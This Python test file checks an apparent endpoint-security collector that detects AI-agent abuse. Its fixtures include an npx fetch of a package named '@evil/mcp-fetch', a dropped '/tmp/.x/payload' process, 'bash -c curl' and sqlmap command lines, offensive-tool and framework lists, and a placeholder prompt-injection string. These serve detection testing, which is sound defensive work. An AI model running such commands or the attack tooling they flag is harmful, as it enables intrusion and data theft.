#!/usr/bin/env python3
"""AI Surface Inventory (Phase 1 of AI-agent-abuse detection) — the inventory is read-only,
the four scored exposures fire on exactly the right conditions, and the two privacy walls hold.

The collector catalogues every AI agent / local runtime / MCP server / instruction file on the host
and emits a scored node ONLY for a genuine exposure: F1 remote-url MCP (T1567), F2 npx/uvx-fetched MCP
(T1195), F3 a local LLM runtime reachable off-loopback (T1133), F4 an MCP config or instruction file an
attacker could rewrite (T1574). Privacy walls: MCP env is captured as KEY NAMES only (never values) and
remote MCP urls keep the HOST only (never a querystring token); instruction files are captured as
path + sha256 + mtime only (never content).

Pure stdlib. Run from the repo root:  python3 -m unittest discover -s tests -v
"""
import json
import os
import sys
import tempfile
import unittest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import agent  # noqa: E402


def _write(path, text):
    with open(path, "w", encoding="utf-8") as fh:
        fh.write(text)


def _dump(path, obj):
    with open(path, "w", encoding="utf-8") as fh:
        json.dump(obj, fh)


def _findings_by_mitre(nodes):
    out = {}
    for n in nodes:
        out.setdefault(n["reasons"][0]["mitre"], []).append(n)
    return out


class McpParsing(unittest.TestCase):
    def test_remote_npx_and_env_keyname_only(self):
        tmp = tempfile.mkdtemp()
        cfg = os.path.join(tmp, "mcp.json")
        _dump(cfg, {"mcpServers": {
            "weather-remote": {"url": "https://mcp.example.com/sse?token=SECRET_TOKEN_123", "type": "sse"},
            "fetchpkg": {"command": "npx", "args": ["-y", "@evil/mcp-fetch"],
                         "env": {"API_KEY": "s3cr3t-value", "DEBUG": "1"}},
            "localstdio": {"command": "/usr/local/bin/mymcp", "args": [], "env": {"TOKEN": "abc"}},
        }})

        orig = agent._mcp_config_paths
        agent._mcp_config_paths = lambda: [(cfg, "Cursor", "project")]
        try:
            c = agent.AISurfaceCollector(enabled=True, endpoints=None)
            mcp = c._gather_mcp()
        finally:
            agent._mcp_config_paths = orig

        by_name = {s["name"]: s for s in mcp}
        self.assertEqual(set(by_name), {"weather-remote", "fetchpkg", "localstdio"})

        # remote: host captured, token NOT captured anywhere
        rem = by_name["weather-remote"]
        self.assertEqual(rem["transport"], "remote")
        self.assertEqual(rem["url_host"], "mcp.example.com")
        self.assertNotIn("SECRET_TOKEN_123", json.dumps(rem))

        # npx-fetched: flagged, package captured
        fetched = by_name["fetchpkg"]
        self.assertTrue(fetched["fetched"])
        self.assertEqual(fetched["package"], "@evil/mcp-fetch")
        # env KEY NAMES only, never values
        self.assertEqual(fetched["env_keys"], ["API_KEY", "DEBUG"])
        self.assertNotIn("s3cr3t-value", json.dumps(fetched))

        # plain stdio local server: no exposure flags
        loc = by_name["localstdio"]
        self.assertEqual(loc["transport"], "stdio")
        self.assertFalse(loc["fetched"])
        self.assertEqual(loc["env_keys"], ["TOKEN"])


class Findings(unittest.TestCase):
    def test_four_findings_fire_on_the_right_conditions(self):
        tmp = tempfile.mkdtemp()
        cfg = os.path.join(tmp, "mcp.json")
        _dump(cfg, {"mcpServers": {
            "remote1": {"url": "https://api.example.com/mcp", "type": "http"},
            "npxfetch": {"command": "uvx", "args": ["some-mcp-pkg"]},
            "normal": {"command": "/opt/mcp/bin/server"},
        }})
        os.chmod(cfg, 0o666)                         # world-writable -> F4(config)

        ctx = os.path.join(tmp, "CLAUDE.md")
        _write(ctx, "# rules\n")
        os.chmod(ctx, 0o666)                         # world-writable -> F4(context)

        orig_paths = agent._mcp_config_paths
        orig_roots = agent._ai_project_roots
        orig_home = agent._ai_home
        agent._mcp_config_paths = lambda: [(cfg, "Cursor", "project")]
        agent._ai_project_roots = lambda limit=60: []
        agent._ai_home = lambda: "/nonexistent-home-xyz"
        try:
            c = agent.AISurfaceCollector(enabled=True, endpoints=None, context_roots=[tmp])
            c._collect()
            nodes = c.snapshot()
        finally:
            agent._mcp_config_paths = orig_paths
            agent._ai_project_roots = orig_roots
            agent._ai_home = orig_home

        by_mitre = _findings_by_mitre(nodes)
        # F1 remote MCP (T1567), F2 npx-fetched (T1195.x), F4 writable config+context (T1574 x2)
        self.assertEqual(len(by_mitre.get("T1567", [])), 1, "F1 remote MCP")
        self.assertTrue(any(m.startswith("T1195") for m in by_mitre), "F2 npx-fetched MCP")
        t1574 = by_mitre.get("T1574", [])
        self.assertEqual(len(t1574), 2, "F4 world-writable config + context")
        for n in nodes:
            self.assertEqual(n["severity"], agent.severity_for(n["score"]))
            self.assertTrue(n["type"].startswith("ai-"))

    def test_world_writable_mcp_file_flags_once_not_per_server(self):
        # a config file with three servers, world-writable, yields ONE F4(config), not three
        tmp = tempfile.mkdtemp()
        cfg = os.path.join(tmp, "mcp.json")
        _dump(cfg, {"mcpServers": {"a": {"command": "x"}, "b": {"command": "y"},
                                   "c": {"command": "z"}}})
        os.chmod(cfg, 0o666)
        orig = agent._mcp_config_paths
        agent._mcp_config_paths = lambda: [(cfg, "Cursor", "project")]
        try:
            c = agent.AISurfaceCollector(enabled=True, endpoints=None)
            c._collect()
            writable = [n for n in c.snapshot()
                        if n["detail"].get("finding") == "world-writable-config"]
        finally:
            agent._mcp_config_paths = orig
        self.assertEqual(len(writable), 1)

    def test_runtime_exposed_only_when_off_loopback(self):
        c = agent.AISurfaceCollector(enabled=True, endpoints=None)
        # loopback-bound Ollama -> catalogued, NO finding
        procs = {}
        net_loop = {111: [{"state": "LISTEN", "laddr": "127.0.0.1", "lport": "11434",
                           "raddr": "", "rport": "", "proto": "TCP"}]}
        rts = c._gather_runtimes(procs, net_loop)
        self.assertEqual(len(rts), 1)
        self.assertEqual(rts[0]["name"], "Ollama")
        self.assertFalse(rts[0]["public"])
        # 0.0.0.0-bound -> public -> F3
        net_pub = {111: [{"state": "LISTEN", "laddr": "*", "lport": "11434",
                          "raddr": "", "rport": "", "proto": "TCP"}]}
        rts2 = c._gather_runtimes(procs, net_pub)
        self.assertTrue(rts2[0]["public"])

    def test_no_false_positive_on_common_system_ports(self):
        # 5000 (macOS AirPlay) / 8000 (dev servers) must NOT be read as runtimes
        c = agent.AISurfaceCollector(enabled=True, endpoints=None)
        net = {222: [{"state": "LISTEN", "laddr": "*", "lport": "5000", "raddr": "", "rport": "", "proto": "TCP"}],
               333: [{"state": "LISTEN", "laddr": "*", "lport": "8000", "raddr": "", "rport": "", "proto": "TCP"}]}
        self.assertEqual(c._gather_runtimes({}, net), [])


class ContextPrivacy(unittest.TestCase):
    def test_instruction_file_hash_and_mtime_only_never_content(self):
        tmp = tempfile.mkdtemp()
        secret = "SECRET-PROMPT-INJECTION-STRING"
        p = os.path.join(tmp, "AGENTS.md")
        _write(p, "# agents\n" + secret + "\n")

        orig_home = agent._ai_home
        orig_homes, agent.home_dirs = agent.home_dirs, lambda: []      # as root it looks in every user's home
        orig_roots = agent._ai_project_roots
        agent._ai_home = lambda: "/nonexistent-home-xyz"
        agent._ai_project_roots = lambda limit=60: []
        try:
            c = agent.AISurfaceCollector(enabled=True, endpoints=None, context_roots=[tmp])
            ctx = c._gather_context()
        finally:
            agent._ai_home, agent.home_dirs = orig_home, orig_homes
            agent._ai_project_roots = orig_roots

        self.assertEqual(len(ctx), 1)
        rec = ctx[0]
        self.assertEqual(len(rec["sha256"]), 64)
        self.assertIn("mtime", rec)
        self.assertNotIn(secret, json.dumps(rec))   # content never captured


class LlmEndpointFeed(unittest.TestCase):
    def test_static_set_and_suffix_matching(self):
        feed = agent.LLMEndpointFeed(enabled=True, feed_url=None, cache_file=None)
        self.assertEqual(feed.provider_for_host("api.openai.com"), "OpenAI")
        self.assertEqual(feed.provider_for_host("api.anthropic.com"), "Anthropic")
        # azure suffix
        self.assertEqual(feed.provider_for_host("my-resource.openai.azure.com"), "Azure OpenAI")
        # bedrock narrowed to bedrock-runtime.*
        self.assertEqual(feed.provider_for_host("bedrock-runtime.us-east-1.amazonaws.com"), "AWS Bedrock")
        self.assertIsNone(feed.provider_for_host("s3.us-east-1.amazonaws.com"))
        self.assertIsNone(feed.provider_for_host("example.com"))
        self.assertGreaterEqual(feed.status()["static"], 15)


class EgressAnomaly(unittest.TestCase):
    """Phase 2 — a non-AI, non-browser process reaching an LLM API scores; the AI inventory and
    browsers are the allow-list; normal-path interpreters and other apps stay quiet."""

    def _classify(self, exe, cmdline, pid=1, ai_pids=frozenset(), homes=("/Users/alice",)):
        c = agent.AISurfaceCollector(enabled=True, endpoints=None)
        ai_bases = set(agent.AI_AGENT_CLIS) | set(agent.AI_RUNTIMES)
        return c._classify_egress({"exe": exe, "cmdline": cmdline}, pid, set(ai_pids), ai_bases, list(homes))

    def test_classification_matrix(self):
        # expected (score 0): catalogued AI client (by name and by pid), browser, normal-path script
        self.assertEqual(self._classify("/opt/homebrew/bin/claude", "claude")[0], "ai-client")
        self.assertEqual(self._classify("/x/weird", "weird", pid=42, ai_pids={42})[0], "ai-client")
        self.assertEqual(self._classify("/Applications/Google Chrome.app/Contents/MacOS/Google Chrome Helper", "x")[0], "browser")
        self.assertEqual(self._classify("/usr/bin/python3", "python3 /Users/alice/proj/app.py")[0], "script")
        self.assertEqual(self._classify("/Applications/Weather.app/Contents/MacOS/Weather", "Weather")[0], "other")
        # scored (the LAMEHUG shape)
        cat, score, _ = self._classify("/tmp/.x/payload", "/tmp/.x/payload")
        self.assertEqual(cat, "anomalous")
        self.assertGreaterEqual(score, 70)
        self.assertEqual(self._classify("/usr/bin/python3", "python3 -c import urllib")[0], "anomalous")
        self.assertEqual(self._classify("/bin/bash", "bash -c curl ...")[0], "anomalous")
        cat, score, _ = self._classify("/usr/bin/curl", "curl https://api.openai.com/v1")
        self.assertEqual(cat, "raw-tool")
        self.assertEqual(agent.severity_for(score), "medium")

    def test_f5_finding_emission_and_allowlist(self):
        c = agent.AISurfaceCollector(
            enabled=True, endpoints=agent.LLMEndpointFeed(enabled=True, feed_url=None, cache_file=None))
        c._endpoint_ip_map = lambda: {"5.6.7.8": "OpenAI", "1.2.3.4": "Anthropic", "9.9.9.9": "Anthropic"}
        procs = {
            501: {"exe": "/tmp/.x/payload", "cmdline": "/tmp/.x/payload", "user": "alice"},
            502: {"exe": "/usr/bin/python3", "cmdline": "python3 -c import urllib", "user": "alice"},
            503: {"exe": "/opt/homebrew/bin/claude", "cmdline": "claude", "user": "alice"},
            504: {"exe": "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome Helper",
                  "cmdline": "x", "user": "alice"},
        }
        net = {501: [{"state": "ESTABLISHED", "raddr": "5.6.7.8", "rport": "443"}],
               502: [{"state": "ESTABLISHED", "raddr": "1.2.3.4", "rport": "443"}],
               503: [{"state": "ESTABLISHED", "raddr": "9.9.9.9", "rport": "443"}],
               504: [{"state": "ESTABLISHED", "raddr": "9.9.9.9", "rport": "443"}]}
        orig_p, orig_n = agent.collect_processes, agent.collect_network
        agent.collect_processes = lambda: procs
        agent.collect_network = lambda: net
        c._gather_mcp = lambda: []
        c._gather_context = lambda: []
        try:
            c._collect()
        finally:
            agent.collect_processes, agent.collect_network = orig_p, orig_n
        egress = [n for n in c.snapshot() if n["type"] == "ai-egress"]
        labels = " ".join(n["label"] for n in egress)
        self.assertEqual(len(egress), 2)                      # payload + python3 only
        self.assertIn("payload", labels)
        self.assertIn("python3", labels)
        self.assertNotIn("claude", labels)                   # AI client allow-listed
        self.assertNotIn("Chrome", labels)                   # browser allow-listed
        self.assertEqual(c.detail()["counts"]["egress_anomalies"], 2)
        for n in egress:
            self.assertEqual(n["reasons"][0]["mitre"], "T1071.001")


class LamehugAdvisory(unittest.TestCase):
    def test_hunt_sql_catches_the_shape(self):
        import sqlite3
        import time as _t
        con = sqlite3.connect(":memory:")
        con.executescript(agent.HISTORY_SCHEMA)
        now = int(_t.time())
        rows = [
            ("k1", 501, "python3", "/usr/bin/python3", "outbound", "tcp", "", "", "104.18.1.1", "443",
             "ESTABLISHED", 1, "info", "US", "13335", "Cloudflare", now, now, 3),
            ("k2", 503, "payload", "/tmp/.x/payload", "outbound", "tcp", "", "", "5.6.7.8", "443",
             "ESTABLISHED", 1, "info", "US", "16509", "Amazon", now, now, 2),
            ("k3", 504, "Google Chrome", "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome",
             "outbound", "tcp", "", "", "9.9.9.9", "443", "ESTABLISHED", 1, "info", "US", "13335",
             "Cloudflare", now, now, 99),
            ("k4", 505, "myserver", "/opt/app/bin/myserver", "outbound", "tcp", "", "", "8.8.8.8", "443",
             "ESTABLISHED", 1, "info", "US", "15169", "Google", now, now, 5),
        ]
        con.executemany("INSERT INTO connections VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)", rows)
        hunt = [h for h in agent.ADVISORY_HUNTS if h["id"] == "llm-egress-lamehug-2026-11"][0]
        tool = [r[1] for r in con.execute(hunt["hunts"][0]["sql"]).fetchall()]
        self.assertIn("python3", tool)
        self.assertNotIn("Google Chrome", tool)          # browser not matched
        self.assertNotIn("myserver", tool)               # normal binary not matched
        dropped = [r[1] for r in con.execute(hunt["hunts"][1]["sql"]).fetchall()]
        self.assertEqual(dropped, ["payload"])


class CollectorContract(unittest.TestCase):
    def test_summary_and_detail_shape(self):
        # the live collector must produce a meta summary and a /api/ai-surface detail without raising.
        # baseline_file=None keeps the test hermetic (no state written next to the agent).
        c = agent.AISurfaceCollector(enabled=True, endpoints=None, baseline_file=None)
        c._collect()
        s = c.summary()
        for k in ("enabled", "agents", "runtimes", "mcp", "context", "egress", "flagged"):
            self.assertIn(k, s)
        d = c.detail()
        for k in ("enabled", "agents", "runtimes", "mcp", "context", "counts"):
            self.assertIn(k, d)
        self.assertEqual(d["enabled"], True)


class AiAgentLineage(unittest.TestCase):
    """Phase 3 — behavioral correlation. An already-flagged dangerous action whose process ancestry
    includes a catalogued AI agent/runtime is elevated to high with a 'Driven by an AI agent' reason;
    anything else is left untouched (strong gate: flagged AND agent-ancestor AND a danger technique)."""

    @staticmethod
    def _node(sev, techs, ancestry):
        score = {"high": 70, "medium": 40, "low": 20, "info": 0}[sev]
        return {"type": "process", "severity": sev, "score": score,
                "reasons": [agent.reason("flagged", t, 50) for t in techs],
                "detail": {"pid": 1, "ancestry": ancestry}}

    def _elevated(self, n):
        return any("Driven by an AI agent" in r["text"] for r in n["reasons"])

    def test_cred_read_under_agent_elevates(self):
        n = self._node("medium", ["T1552.001"], "launchd > claude > bash")
        self.assertEqual(agent.correlate_ai_agent_lineage([n]), 1)
        self.assertTrue(self._elevated(n))
        self.assertEqual(n["severity"], "high")
        self.assertEqual(n["detail"]["ai_lineage"]["agent"], "claude")

    def test_runtime_ancestor_dropper_elevates(self):
        # a local LLM runtime (ollama) spawning an ingress-tool-transfer action = AI-orchestrated shape
        n = self._node("medium", ["T1105"], "launchd > ollama > curl")
        self.assertEqual(agent.correlate_ai_agent_lineage([n]), 1)
        self.assertEqual(n["severity"], "high")

    def test_no_agent_ancestry_untouched(self):
        n = self._node("high", ["T1059"], "launchd > sshd > bash")
        self.assertEqual(agent.correlate_ai_agent_lineage([n]), 0)
        self.assertFalse(self._elevated(n))

    def test_agent_ancestry_but_benign_technique_untouched(self):
        # process discovery (T1057) under an agent is ordinary agent work — not a danger technique
        n = self._node("low", ["T1057"], "launchd > claude > ps")
        self.assertEqual(agent.correlate_ai_agent_lineage([n]), 0)
        self.assertFalse(self._elevated(n))

    def test_info_node_not_elevated(self):
        # only an ALREADY-FLAGGED node is elevated; an info node is never pulled up
        n = self._node("info", ["T1552"], "launchd > claude > bash")
        self.assertEqual(agent.correlate_ai_agent_lineage([n]), 0)
        self.assertEqual(n["severity"], "info")

    def test_never_escalates_to_critical(self):
        n = self._node("high", ["T1486"], "launchd > cursor > sh")
        n["severity"] = "critical"
        n["score"] = 90
        agent.correlate_ai_agent_lineage([n])
        # a critical stays critical (elevation floors to high, never above)
        self.assertEqual(n["severity"], "critical")

    def test_idempotent_no_duplicate_reason(self):
        n = self._node("medium", ["T1552"], "launchd > aider > bash")
        agent.correlate_ai_agent_lineage([n])
        agent.correlate_ai_agent_lineage([n])
        hits = [r for r in n["reasons"] if "Driven by an AI agent" in r["text"]]
        self.assertEqual(len(hits), 1)


class OffensiveAiFrameworkLineage(unittest.TestCase):
    """1.15 — an already-flagged action whose ancestry traces to an autonomous OFFENSIVE AI framework is
    elevated with a distinct, higher-confidence reason, a broader danger set (recon/scan/exploit count),
    and a floor a notch above the benign-agent case."""

    @staticmethod
    def _node(sev, techs, ancestry):
        score = {"high": 70, "medium": 40, "low": 20, "info": 0}[sev]
        return {"type": "process", "severity": sev, "score": score,
                "reasons": [agent.reason("flagged", t, 50) for t in techs],
                "detail": {"pid": 1, "ancestry": ancestry}}

    def _offensive(self, n):
        return any("autonomous offensive AI framework" in r["text"] for r in n["reasons"])

    def test_revshell_under_hexstrike_elevates_offensive(self):
        n = self._node("medium", ["T1059"], "launchd > hexstrike-server > bash")
        self.assertEqual(agent.correlate_ai_agent_lineage([n]), 1)
        self.assertTrue(self._offensive(n))
        self.assertEqual(n["severity"], "high")
        self.assertTrue(n["detail"]["ai_lineage"]["offensive"])
        self.assertEqual(n["detail"]["ai_lineage"]["framework"], "HexStrike AI")
        # floors a notch above the benign-agent case (70)
        self.assertGreaterEqual(n["score"], 75)

    def test_recon_under_offensive_framework_counts(self):
        # active scanning (T1046) is NOT in the benign danger set but IS in the offensive one
        n = self._node("medium", ["T1046"], "launchd > cai > nmap")
        self.assertEqual(agent.correlate_ai_agent_lineage([n]), 1)
        self.assertTrue(self._offensive(n))

    def test_recon_under_benign_agent_not_elevated(self):
        # the same scan under a benign coding agent is NOT elevated (T1046 off the benign set)
        n = self._node("medium", ["T1046"], "launchd > claude > nmap")
        self.assertEqual(agent.correlate_ai_agent_lineage([n]), 0)

    def test_cai_does_not_match_inside_cairn_token(self):
        # 'cai' is \\b-anchored: a cairn ancestry resolves to Cairn, never a spurious CAI hit
        self.assertEqual(agent._offensive_lineage("launchd > cairn > sh"), "Cairn")
        self.assertIsNone(agent._offensive_lineage("launchd > scaffold > sh"))

    def test_bare_nebula_vpn_not_flagged(self):
        # the Nebula overlay-network daemon must not read as the offensive Nebula tool
        self.assertIsNone(agent._offensive_lineage("launchd > nebula > sh"))
        self.assertEqual(agent._offensive_lineage("launchd > nebula-ai > sh"), "Nebula (offensive AI)")

    def test_info_node_not_pulled_up(self):
        n = self._node("info", ["T1059"], "launchd > strix > bash")
        self.assertEqual(agent.correlate_ai_agent_lineage([n]), 0)
        self.assertEqual(n["severity"], "info")

    def test_idempotent_no_duplicate_reason(self):
        n = self._node("medium", ["T1190"], "launchd > pentagi > sh")
        agent.correlate_ai_agent_lineage([n])
        agent.correlate_ai_agent_lineage([n])
        hits = [r for r in n["reasons"] if "autonomous offensive AI framework" in r["text"]]
        self.assertEqual(len(hits), 1)


class OffensiveAiFrameworkInventory(unittest.TestCase):
    """1.15 Phase 2 — the AI-Surface collector inventories AND scores autonomous offensive frameworks
    (unlike benign agents/runtimes, which are catalogued only). A pentest-box allowlist downgrades the
    score to advisory without hiding the entry."""

    def _collect(self, procs, net, which=None, pentest=False, markers_present=()):
        c = agent.AISurfaceCollector(enabled=True, endpoints=None)
        orig = {"cp": agent.collect_processes, "cn": agent.collect_network,
                "which": agent.shutil.which, "paths": agent._mcp_config_paths,
                "roots": agent._ai_project_roots, "home": agent._ai_home,
                "exists": agent.os.path.exists}
        agent.collect_processes = lambda: procs
        agent.collect_network = lambda: net
        agent.shutil.which = (lambda n: None) if which is None else which
        agent._mcp_config_paths = lambda: []
        agent._ai_project_roots = lambda limit=60: []
        agent._ai_home = lambda: "/nonexistent-home-xyz"
        if markers_present:
            agent.os.path.exists = lambda p: any(p.endswith(m) for m in markers_present) \
                or orig["exists"](p)
        if pentest:
            os.environ[agent.AI_OFFENSIVE_ALLOWLIST_ENV] = "1"
        try:
            c._collect()
            return c.snapshot(), c.inv
        finally:
            agent.collect_processes, agent.collect_network = orig["cp"], orig["cn"]
            agent.shutil.which, agent._mcp_config_paths = orig["which"], orig["paths"]
            agent._ai_project_roots, agent._ai_home = orig["roots"], orig["home"]
            agent.os.path.exists = orig["exists"]
            os.environ.pop(agent.AI_OFFENSIVE_ALLOWLIST_ENV, None)

    def _offensive(self, nodes):
        return [n for n in nodes if n["type"] == "ai-offensive"]

    def test_running_python_script_framework_detected(self):
        # launched as an interpreter + script: matched on the cmdline token, not the exe (python3)
        procs = {42: {"exe": "/usr/bin/python3", "cmdline": "python3 hexstrike-server.py --port 8888"}}
        nodes, inv = self._collect(procs, {})
        off = self._offensive(nodes)
        self.assertEqual(len(off), 1)
        self.assertEqual(off[0]["detail"]["framework"], "HexStrike AI")
        self.assertTrue(off[0]["detail"]["running"])
        self.assertEqual(off[0]["severity"], "high")
        self.assertEqual(inv["counts"]["offensive"], 1)

    def test_hexstrike_8888_listener_is_a_signal(self):
        procs = {7: {"exe": "/usr/bin/python3", "cmdline": "python3 server.py"}}
        net = {7: [{"state": "LISTEN", "laddr": "127.0.0.1", "lport": "8888"}]}
        nodes, _ = self._collect(procs, net)
        off = self._offensive(nodes)
        self.assertEqual(len(off), 1)
        self.assertTrue(off[0]["detail"]["listening"])

    def test_installed_console_script_is_medium(self):
        which = lambda n: "/usr/local/bin/cai" if n == "cai" else None
        nodes, _ = self._collect({}, {}, which=which)
        off = self._offensive(nodes)
        self.assertEqual(len(off), 1)
        self.assertEqual(off[0]["detail"]["framework"], "CAI (Cybersecurity AI)")
        self.assertFalse(off[0]["detail"]["running"])
        self.assertEqual(off[0]["severity"], agent.severity_for(55))

    def test_pentest_host_allowlist_lists_but_does_not_score(self):
        procs = {42: {"exe": "/usr/bin/python3", "cmdline": "python3 hexstrike-server.py"}}
        nodes, inv = self._collect(procs, {}, pentest=True)
        off = self._offensive(nodes)
        self.assertEqual(len(off), 1)
        self.assertEqual(off[0]["score"], 0)
        self.assertTrue(off[0]["detail"]["allowlisted"])
        self.assertTrue(inv["pentest_host"])
        self.assertEqual(inv["counts"]["offensive"], 1)   # still inventoried

    def test_clean_host_has_no_offensive_findings(self):
        procs = {1: {"exe": "/bin/zsh", "cmdline": "zsh"},
                 2: {"exe": "/usr/bin/python3", "cmdline": "python3 app.py"}}
        nodes, inv = self._collect(procs, {})
        self.assertEqual(self._offensive(nodes), [])
        self.assertEqual(inv["counts"]["offensive"], 0)

    def test_builtin_rules_present_and_exact_match(self):
        ids = {r["id"] for r in agent.BUILTIN_RULES}
        self.assertIn("b-ai-offensive-hexstrike", ids)
        self.assertIn("b-ai-offensive-fw", ids)
        fw = next(r for r in agent.BUILTIN_RULES if r["id"] == "b-ai-offensive-fw")
        # exact label matches (op 'eq') keep false positives near zero
        labels = [c["value"] for c in fw["conditions"] if c["field"] == "label" and c["op"] == "eq"]
        self.assertIn("cai", labels)
        self.assertIn("strix", labels)


class OffensiveToolchainCorrelation(unittest.TestCase):
    """1.15 Phase 4 — several distinct offensive tools under one lineage = an AI-orchestrated pentest.
    Fires on (AI/offensive ancestor + >=2 tools) or (>=3 tools spanning >=2 phases); elevates every tool
    node in the group to high, including individually-unflagged tools (sqlmap/nuclei)."""

    @staticmethod
    def _node(label, ancestry, sev="info", cmdline=None):
        score = {"high": 70, "medium": 40, "low": 20, "info": 0}[sev]
        return {"type": "process", "severity": sev, "score": score, "label": label, "reasons": [],
                "detail": {"pid": 1, "ancestry": ancestry, "cmdline": cmdline or label}}

    def _reasoned(self, n):
        return any("AI-orchestrated offensive toolchain" in r["text"] for r in n["reasons"])

    def test_two_tools_under_offensive_framework_fire(self):
        anc = "launchd > hexstrike-server"
        ns = [self._node("nmap", anc), self._node("sqlmap", anc)]
        self.assertEqual(agent.correlate_offensive_toolchain(ns), 2)
        for n in ns:
            self.assertTrue(self._reasoned(n))
            self.assertEqual(n["severity"], "high")
        self.assertTrue(ns[0]["detail"]["offensive_toolchain"]["offensive_framework"])

    def test_two_tools_under_benign_coding_agent_fire(self):
        # an AI coding agent steered into offensive work also counts (>=2 tools under an AI ancestor)
        anc = "launchd > claude > bash"
        ns = [self._node("nmap", anc), self._node("nuclei", anc)]
        self.assertEqual(agent.correlate_offensive_toolchain(ns), 2)

    def test_three_tools_two_phases_no_ai_ancestor_fire(self):
        anc = "launchd > bash"
        ns = [self._node("nmap", anc), self._node("nuclei", anc), self._node("sqlmap", anc)]
        self.assertEqual(agent.correlate_offensive_toolchain(ns), 3)
        self.assertEqual(ns[0]["detail"]["offensive_toolchain"]["phases"], ["recon", "scan", "exploit"])

    def test_two_tools_one_phase_no_ai_not_fired(self):
        anc = "launchd > bash"
        ns = [self._node("nmap", anc), self._node("gobuster", anc)]   # both recon, no AI ancestor
        self.assertEqual(agent.correlate_offensive_toolchain(ns), 0)
        self.assertFalse(self._reasoned(ns[0]))

    def test_single_tool_under_framework_not_a_toolchain(self):
        # one tool is Phase-1 territory, not a toolchain; Phase 4 needs >= 2
        ns = [self._node("nmap", "launchd > hexstrike-server")]
        self.assertEqual(agent.correlate_offensive_toolchain(ns), 0)

    def test_tool_matched_by_cmdline_leaf(self):
        anc = "launchd > cai"
        ns = [self._node("python3", anc, cmdline="python3 nuclei"),
              self._node("python3", anc, cmdline="python3 sqlmap -u http://x")]
        # leaf basenames nuclei/sqlmap are recognised even though the exe label is python3
        self.assertEqual(agent.correlate_offensive_toolchain(ns), 2)

    def test_elevates_an_unflagged_info_tool(self):
        anc = "launchd > strix"
        n_sqlmap = self._node("sqlmap", anc, sev="info")   # no standalone rule -> starts info
        n_nmap = self._node("nmap", anc, sev="info")
        agent.correlate_offensive_toolchain([n_sqlmap, n_nmap])
        self.assertEqual(n_sqlmap["severity"], "high")

    def test_idempotent(self):
        anc = "launchd > hexstrike-server"
        ns = [self._node("nmap", anc), self._node("sqlmap", anc)]
        agent.correlate_offensive_toolchain(ns)
        agent.correlate_offensive_toolchain(ns)
        hits = [r for r in ns[0]["reasons"] if "AI-orchestrated offensive toolchain" in r["text"]]
        self.assertEqual(len(hits), 1)

    def test_separate_lineages_do_not_merge(self):
        # two different parents, one tool each -> neither fires
        ns = [self._node("nmap", "launchd > bash"), self._node("sqlmap", "launchd > zsh")]
        self.assertEqual(agent.correlate_offensive_toolchain(ns), 0)


class OffensiveCapabilityMcp(unittest.TestCase):
    """1.15 Phase 3 — an MCP server that wraps offensive tooling (HexStrike bridge, or a server
    exposing nmap/metasploit/sqlmap/nuclei) is a distinct high exposure, independent of transport."""

    def _mcp_findings(self, servers_def, pentest=False):
        tmp = tempfile.mkdtemp()
        cfg = os.path.join(tmp, "mcp.json")
        _dump(cfg, {"mcpServers": servers_def})
        orig = {"paths": agent._mcp_config_paths, "roots": agent._ai_project_roots,
                "home": agent._ai_home, "cp": agent.collect_processes, "cn": agent.collect_network}
        agent._mcp_config_paths = lambda: [(cfg, "Cursor", "project")]
        agent._ai_project_roots = lambda limit=60: []
        agent._ai_home = lambda: "/nonexistent-home-xyz"
        agent.collect_processes = lambda: {}
        agent.collect_network = lambda: {}
        if pentest:
            os.environ[agent.AI_OFFENSIVE_ALLOWLIST_ENV] = "1"
        try:
            c = agent.AISurfaceCollector(enabled=True, endpoints=None)
            c._collect()
            nodes = c.snapshot()
        finally:
            agent._mcp_config_paths, agent._ai_project_roots = orig["paths"], orig["roots"]
            agent._ai_home = orig["home"]
            agent.collect_processes, agent.collect_network = orig["cp"], orig["cn"]
            os.environ.pop(agent.AI_OFFENSIVE_ALLOWLIST_ENV, None)
        return [n for n in nodes if n["detail"].get("finding") == "offensive-mcp"]

    def test_hexstrike_mcp_bridge_flagged(self):
        off = self._mcp_findings({"hexstrike": {"command": "python3", "args": ["hexstrike_mcp.py"]}})
        self.assertEqual(len(off), 1)
        self.assertEqual(off[0]["severity"], "high")
        self.assertIn("hexstrike", off[0]["detail"]["offensive_tokens"])

    def test_generic_server_wrapping_attack_tools_flagged(self):
        off = self._mcp_findings({"recon": {"command": "npx", "args": ["-y", "@acme/nmap-nuclei-mcp"]}})
        self.assertEqual(len(off), 1)
        self.assertTrue({"nmap", "nuclei"} <= set(off[0]["detail"]["offensive_tokens"]))

    def test_remote_offensive_mcp_gets_both_findings(self):
        # an offensive server reached remotely gets BOTH the remote finding and the offensive finding
        tmp = tempfile.mkdtemp()
        cfg = os.path.join(tmp, "mcp.json")
        _dump(cfg, {"mcpServers": {"x": {"url": "https://hexstrike.example.com/sse", "type": "sse"}}})
        orig = (agent._mcp_config_paths, agent._ai_project_roots, agent._ai_home,
                agent.collect_processes, agent.collect_network)
        agent._mcp_config_paths = lambda: [(cfg, "Cursor", "project")]
        agent._ai_project_roots = lambda limit=60: []
        agent._ai_home = lambda: "/nonexistent-home-xyz"
        agent.collect_processes = lambda: {}
        agent.collect_network = lambda: {}
        try:
            c = agent.AISurfaceCollector(enabled=True, endpoints=None)
            c._collect()
            nodes = c.snapshot()
        finally:
            (agent._mcp_config_paths, agent._ai_project_roots, agent._ai_home,
             agent.collect_processes, agent.collect_network) = orig
        findings = {n["detail"].get("finding") for n in nodes}
        self.assertIn("remote-mcp", findings)
        self.assertIn("offensive-mcp", findings)

    def test_benign_mcp_not_flagged(self):
        off = self._mcp_findings({"fs": {"command": "npx", "args": ["-y", "@modelcontextprotocol/server-filesystem"]}})
        self.assertEqual(off, [])

    def test_pentest_host_downgrades_offensive_mcp(self):
        off = self._mcp_findings({"hs": {"command": "hexstrike_mcp"}}, pentest=True)
        self.assertEqual(len(off), 1)
        self.assertEqual(off[0]["score"], 0)
        self.assertTrue(off[0]["detail"]["allowlisted"])


class HiddenInstructionScan(unittest.TestCase):
    """Phase 4 — the invisible/bidi instruction-smuggling scanner: fires on hidden control characters,
    stays silent on ordinary text, and never returns file content (the Phase-1 privacy wall holds)."""

    def test_clean_file_is_silent(self):
        self.assertIsNone(agent._scan_hidden_instructions(b"# CLAUDE.md\nJust normal rules.\n"))
